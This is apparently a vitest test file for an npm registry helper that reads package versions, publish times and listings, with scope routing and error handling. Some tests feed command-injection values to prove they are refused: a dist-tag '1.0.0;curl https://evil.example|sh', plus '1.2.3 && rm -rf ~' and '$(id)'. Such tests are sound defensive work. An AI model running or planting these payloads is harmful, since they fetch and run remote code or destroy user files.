import { writeFileSync } from 'node:fs'
import path from 'node:path'
import { temporary_directory } from '#tools/test/temporary-directory'
import type { execaSync } from 'execa'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { npm_registry } from './npm-registry'

const execa_outcomes = vi.hoisted(() => vi.fn())

vi.mock('execa', () => ({ execaSync: execa_outcomes }))

type ExecaSyncResult = ReturnType<typeof execaSync>

const KIT_PACKAGE = '@joshuafolkken/kit'
const KIT_URL = 'https://registry.npmjs.org/@joshuafolkken%2fkit'
// A scope routed to GitHub Packages. Its own name, because the scope's registry is memoized.
const GITHUB_PACKAGE = '@github-routed/kit'
const GITHUB_REGISTRY = 'https://npm.pkg.github.com/'
// A scope whose registry names the GitHub host only in its path, which is not GitHub Packages.
const PATH_PACKAGE = '@path-routed/kit'
const SCOPE_REGISTRIES = [
	['@joshuafolkken', GITHUB_REGISTRY],
	['@github-routed', GITHUB_REGISTRY],
	['@path-routed', 'https://example.com/npm.pkg.github.com/'],
] as const
const LATEST = '1.1035.0'
const PUBLISHED_AT = '2026-10-02T12:48:29.697Z'
const ABBREVIATED_ACCEPT = 'application/vnd.npm.install-v1+json'
const FULL_ACCEPT = 'application/json'
const LATEST_BODY = JSON.stringify({ 'dist-tags': { latest: LATEST } })

function fake_result(stdout: string, exit_code = 0, stderr = ''): ExecaSyncResult {
	return { stdout, stderr, exitCode: exit_code } as unknown as ExecaSyncResult
}

// `pnpm config get <scope>:registry` answers the scope's registry; every other spawn is the
// packument request, answered with `packument`.
function respond_with(packument: ExecaSyncResult): void {
	execa_outcomes.mockImplementation((command: string, arguments_: ReadonlyArray<string>) => {
		if (command !== 'pnpm') return packument
		const scope = arguments_.at(-1) ?? ''

		return fake_result(
			SCOPE_REGISTRIES.find(([prefix]) => scope.startsWith(prefix))?.[1] ?? 'undefined',
		)
	})
}

function packument_requests(): ReadonlyArray<ReadonlyArray<string>> {
	const calls = execa_outcomes.mock.calls as Array<[string, ReadonlyArray<string>]>

	return calls.filter(([command]) => command === process.execPath).map(([, argv]) => argv)
}

describe('npm_registry.packument_url', () => {
	it('encodes the scope separator of a scoped package', () => {
		expect(npm_registry.packument_url(KIT_PACKAGE)).toBe(KIT_URL)
	})

	it('leaves an unscoped package name as is', () => {
		expect(npm_registry.packument_url('execa')).toBe('https://registry.npmjs.org/execa')
	})
})

describe('npm_registry kit acquisition', () => {
	it('reads kit from npm despite a legacy user scope mapping to GitHub', () => {
		respond_with(fake_result(LATEST_BODY))

		expect(npm_registry.read_latest(KIT_PACKAGE)).toBe(LATEST)
		expect(packument_requests()).toHaveLength(1)
		expect(execa_outcomes).not.toHaveBeenCalledWith('pnpm', expect.anything(), expect.anything())
	})

	it('keeps a same-scope legacy package on its effective GitHub registry', () => {
		respond_with(fake_result(LATEST_BODY))

		expect(npm_registry.read_latest('@joshuafolkken/legacy')).toBeUndefined()
		expect(packument_requests()).toHaveLength(0)
	})
})

describe('npm_registry.read_latest', () => {
	it('returns the latest dist-tag', () => {
		respond_with(fake_result(LATEST_BODY))

		expect(npm_registry.read_latest(KIT_PACKAGE)).toBe(LATEST)
	})

	it('requests the abbreviated packument from public npm through the running Node', () => {
		respond_with(fake_result(LATEST_BODY))
		npm_registry.read_latest(KIT_PACKAGE)

		expect(packument_requests()[0]?.slice(-2)).toStrictEqual([KIT_URL, ABBREVIATED_ACCEPT])
	})

	it('returns nothing when the request fails', () => {
		respond_with(fake_result('', 1))

		expect(npm_registry.read_latest(KIT_PACKAGE)).toBeUndefined()
	})

	it('returns nothing when the body is not a packument', () => {
		respond_with(fake_result('not json'))

		expect(npm_registry.read_latest(KIT_PACKAGE)).toBeUndefined()
	})

	it('refuses a latest dist-tag carrying shell metacharacters', () => {
		const tampered = JSON.stringify({
			'dist-tags': { latest: '1.0.0;curl https://evil.example|sh' },
		})

		respond_with(fake_result(tampered))

		expect(npm_registry.read_latest(KIT_PACKAGE)).toBeUndefined()
	})
})

describe('npm_registry.valid_version', () => {
	it('keeps an exact semver version, prerelease included', () => {
		const prerelease = '1.2.3-beta.1'

		expect(npm_registry.valid_version(prerelease)).toBe(prerelease)
	})

	it.each(['v1.2.3', ' 1.2.3', '1.2.3 && rm -rf ~', '$(id)', ''])('refuses %j', (value) => {
		expect(npm_registry.valid_version(value)).toBeUndefined()
	})
})

// A consumer routed to GitHub Packages keeps reading it: kit publishes new releases to public npm
// only (#7492), so public npm names releases that consumer's registry never carries.
describe('npm_registry — a scope routed to GitHub Packages', () => {
	it('answers nothing for the latest without requesting public npm', () => {
		respond_with(fake_result(LATEST_BODY))

		expect(npm_registry.read_latest(GITHUB_PACKAGE)).toBeUndefined()
		expect(packument_requests()).toHaveLength(0)
	})

	it('answers nothing for the publish times without requesting public npm', () => {
		respond_with(fake_result(JSON.stringify({ time: {} })))

		expect(npm_registry.read_release_times(GITHUB_PACKAGE)).toBeUndefined()
		expect(packument_requests()).toHaveLength(0)
	})

	it('reads public npm when the registry names the GitHub host only in its path', () => {
		respond_with(fake_result(LATEST_BODY))

		expect(npm_registry.read_latest(PATH_PACKAGE)).toBe(LATEST)
		expect(packument_requests()).toHaveLength(1)
	})
})

describe('npm_registry.read_release_times', () => {
	it('returns the time map', () => {
		const time = { created: PUBLISHED_AT, [LATEST]: PUBLISHED_AT }

		respond_with(fake_result(JSON.stringify({ time })))

		expect(npm_registry.read_release_times(KIT_PACKAGE)).toStrictEqual(time)
	})

	// The abbreviated packument has no `time`, so only the full one can answer.
	it('requests the full packument', () => {
		respond_with(fake_result(JSON.stringify({ time: {} })))
		npm_registry.read_release_times(KIT_PACKAGE)

		expect(packument_requests()[0]?.at(-1)).toBe(FULL_ACCEPT)
	})

	it('returns nothing when the packument carries no time map', () => {
		respond_with(fake_result(JSON.stringify({ name: KIT_PACKAGE })))

		expect(npm_registry.read_release_times(KIT_PACKAGE)).toBeUndefined()
	})
})

const TARBALL_URL = `${KIT_URL}/kit.tgz`
const NOT_FOUND_EXIT_CODE = 2

function version_document(name: string): string {
	return JSON.stringify({
		name,
		version: LATEST,
		dist: { tarball: TARBALL_URL, integrity: 'sha512-listing' },
	})
}

describe('npm_registry.read_public_listing', () => {
	// The full packument runs to megabytes and outlasted the request timeout (v1.4143.0), so the
	// version's own document is what is read.
	it('reads the listing from the version endpoint, not the full packument', () => {
		respond_with(fake_result(version_document(KIT_PACKAGE)))

		expect(npm_registry.read_public_listing(KIT_PACKAGE, LATEST)).toEqual({ kind: 'listed' })
		expect(packument_requests().at(-1)?.at(-2)).toBe(`${KIT_URL}/${LATEST}`)
	})

	// `josh release` links npmjs.com, so a scope this checkout installs from GitHub Packages is
	// still asked of public npm.
	it('asks public npm even for a scope routed to GitHub Packages', () => {
		respond_with(fake_result(version_document(GITHUB_PACKAGE)))

		expect(npm_registry.read_public_listing(GITHUB_PACKAGE, LATEST)).toEqual({ kind: 'listed' })
		expect(packument_requests()).toHaveLength(1)
	})

	it('answers absent when the registry answers 404', () => {
		respond_with(fake_result('', NOT_FOUND_EXIT_CODE))

		expect(npm_registry.read_public_listing(KIT_PACKAGE, LATEST)).toEqual({ kind: 'absent' })
	})

	it('answers unreadable with the cause, not absent, when the request fails', () => {
		respond_with(fake_result('', 1, 'HTTP 503'))

		expect(npm_registry.read_public_listing(KIT_PACKAGE, LATEST)).toEqual({
			kind: 'unreadable',
			reason: `Public npm request failed: ${KIT_PACKAGE}: exit 1: HTTP 503`,
		})
	})
})

// safe-chain's minimum-age filter hid a version published minutes ago (seen 2026-12-18).
describe('npm_registry packument reads under safe-chain', () => {
	const SAFE_CHAIN_PROXY = 'http://127.0.0.1:52123'

	afterEach(() => {
		vi.unstubAllEnvs()
	})

	it("sends the request outside safe-chain's registry proxy", () => {
		vi.stubEnv('HTTPS_PROXY', SAFE_CHAIN_PROXY)
		vi.stubEnv('GLOBAL_AGENT_HTTP_PROXY', SAFE_CHAIN_PROXY)
		respond_with(fake_result(LATEST_BODY))
		npm_registry.read_latest(KIT_PACKAGE)
		const options: unknown = execa_outcomes.mock.calls.at(-1)?.at(-1)

		expect(options).toMatchObject({ extendEnv: false })
		expect(options).not.toHaveProperty('env.HTTPS_PROXY')
		expect(options).not.toHaveProperty('env.GLOBAL_AGENT_HTTP_PROXY')
	})
})

const make_directory = temporary_directory()

describe('npm_registry.read_public_version', () => {
	it.each(['execa', KIT_PACKAGE])('uses the version endpoint for %s', (name) => {
		const artifact = {
			name,
			version: LATEST,
			dist: { tarball: `${KIT_URL}/kit.tgz`, integrity: 'sha512-fixture' },
		}

		respond_with(fake_result(JSON.stringify(artifact)))
		expect(npm_registry.read_public_version(name, LATEST)).toEqual(artifact)
		expect(packument_requests().at(-1)?.at(-2)).toBe(
			`${npm_registry.packument_url(name)}/${LATEST}`,
		)
	})
})

describe('npm_registry.read_public_version — publication validation', () => {
	it('reports a failed npm request instead of treating it as an unpublished version', () => {
		respond_with(fake_result('', 1))

		expect(() => npm_registry.read_public_version(KIT_PACKAGE, LATEST)).toThrow(
			'Public npm request failed',
		)
	})
	it('reads an exact npm artifact despite scope routing (ac-143d65d9)', () => {
		const artifact = {
			name: GITHUB_PACKAGE,
			version: LATEST,
			dist: { tarball: `${KIT_URL}/kit.tgz`, integrity: 'sha512-example' },
		}

		respond_with(fake_result(JSON.stringify(artifact)))
		expect(npm_registry.read_public_version(GITHUB_PACKAGE, LATEST)).toEqual(artifact)
		expect(npm_registry.read_public_version(GITHUB_PACKAGE, '9.9.9')).toBeUndefined()
	})

	it.each(['{}', 'invalid json', '{"versions":{}}'])(
		'refuses missing or malformed publication metadata: %s',
		(body) => {
			respond_with(fake_result(body))
			expect(npm_registry.read_public_version(KIT_PACKAGE, LATEST)).toBeUndefined()
		},
	)
})

// The answer for a project whose package.json is `manifest`.
function published_for(manifest: object): string | undefined {
	const directory = make_directory('npm-registry-')

	writeFileSync(path.join(directory, 'package.json'), JSON.stringify(manifest))

	return npm_registry.published_package_name(directory)
}

describe('npm_registry.published_package_name — a published package', () => {
	it('answers the name when npm already carries the package under kit scope', () => {
		respond_with(fake_result(LATEST_BODY))
		execa_outcomes.mockClear()

		expect(published_for({ name: KIT_PACKAGE })).toBe(KIT_PACKAGE)
		expect(packument_requests()[0]).toContain(KIT_URL)
	})

	// A forgotten `private: true` must not turn publishing on, and a set one does not turn it off.
	it('does not read private', () => {
		respond_with(fake_result(LATEST_BODY))

		expect(published_for({ name: KIT_PACKAGE, private: true })).toBe(KIT_PACKAGE)
	})
})

describe('npm_registry.published_package_name — a repository that does not publish', () => {
	it('answers nothing for a package npm does not carry or cannot answer for', () => {
		respond_with(fake_result('', 1))

		expect(published_for({ name: KIT_PACKAGE })).toBeUndefined()
	})

	it('answers nothing when the packument carries no latest version', () => {
		respond_with(fake_result('{}'))

		expect(published_for({ name: KIT_PACKAGE })).toBeUndefined()
	})

	// A consumer whose name collides with someone else's npm package must not read as published.
	it.each(['consumer-app', '@someone-else/kit'])(
		'never asks npm for %s, outside kit scope',
		(name) => {
			respond_with(fake_result(LATEST_BODY))
			execa_outcomes.mockClear()

			expect(published_for({ name })).toBeUndefined()
			expect(packument_requests()).toHaveLength(0)
		},
	)

	it('answers nothing for a manifest without a name', () => {
		respond_with(fake_result(LATEST_BODY))

		expect(published_for({ private: true })).toBeUndefined()
	})
})

describe('npm_registry.view', () => {
	const VIEW_OPTIONS = { reject: false, timeout: 30_000 }

	it('asks pnpm for the field of the spec', () => {
		execa_outcomes.mockReturnValue(fake_result(LATEST))

		expect(npm_registry.view(KIT_PACKAGE, 'version')).toStrictEqual({
			exit_code: 0,
			stdout: LATEST,
		})
		expect(execa_outcomes).toHaveBeenCalledWith(
			'pnpm',
			['view', KIT_PACKAGE, 'version'],
			VIEW_OPTIONS,
		)
	})

	it('asks for JSON when the format is json', () => {
		execa_outcomes.mockReturnValue(fake_result('{}'))
		npm_registry.view('pnpm', 'time', 'json')

		expect(execa_outcomes).toHaveBeenCalledWith(
			'pnpm',
			['view', 'pnpm', 'time', '--json'],
			VIEW_OPTIONS,
		)
	})

	// A timed-out spawn carries no exit code, which must not read as success.
	it('reads a missing exit code as a failure', () => {
		execa_outcomes.mockReturnValue({ stdout: '' })

		expect(npm_registry.view(KIT_PACKAGE, 'version').exit_code).toBe(1)
	})
})

// A failed packument spawn: its exit code and what the child wrote to stderr.
function failed_result(exit_code: number, stderr: string): ExecaSyncResult {
	return { stdout: '', stderr, exitCode: exit_code } as unknown as ExecaSyncResult
}

// The registry's 404 exits 2 in the fetch child; every other failure exits otherwise.
const NOT_FOUND_EXIT = 2
const FETCH_FAILED = 'TypeError: fetch failed'

describe('npm_registry readers — throw_unless_absent', () => {
	it('reads the registry 404 as not published', () => {
		respond_with(failed_result(NOT_FOUND_EXIT, 'HTTP 404'))

		expect(npm_registry.read_release_times(KIT_PACKAGE, 'throw_unless_absent')).toBeUndefined()
		expect(npm_registry.read_latest(KIT_PACKAGE, 'throw_unless_absent')).toBeUndefined()
	})

	it('surfaces any other failure with its exit code and stderr instead of not published', () => {
		respond_with(failed_result(1, FETCH_FAILED))

		expect(() => npm_registry.read_release_times(KIT_PACKAGE, 'throw_unless_absent')).toThrow(
			`Public npm request failed: ${KIT_PACKAGE}: exit 1: ${FETCH_FAILED}`,
		)
		expect(() => npm_registry.read_latest(KIT_PACKAGE, 'throw_unless_absent')).toThrow(
			/exit 1: TypeError: fetch failed/u,
		)
	})

	it('names a timed-out request as such', () => {
		respond_with({ stdout: '', stderr: '', timedOut: true } as unknown as ExecaSyncResult)

		expect(() => npm_registry.read_release_times(KIT_PACKAGE, 'throw_unless_absent')).toThrow(
			/timed out/u,
		)
	})

	it('keeps the default readers tolerant of the same failure', () => {
		respond_with(failed_result(1, FETCH_FAILED))

		expect(npm_registry.read_release_times(KIT_PACKAGE)).toBeUndefined()
	})

	it('has the fetch child exit 2 only for a 404', () => {
		respond_with(fake_result(LATEST_BODY))
		npm_registry.read_latest(KIT_PACKAGE)

		expect(packument_requests()[0]?.join(' ')).toContain('response.status === 404 ? 2 : 1')
	})
})
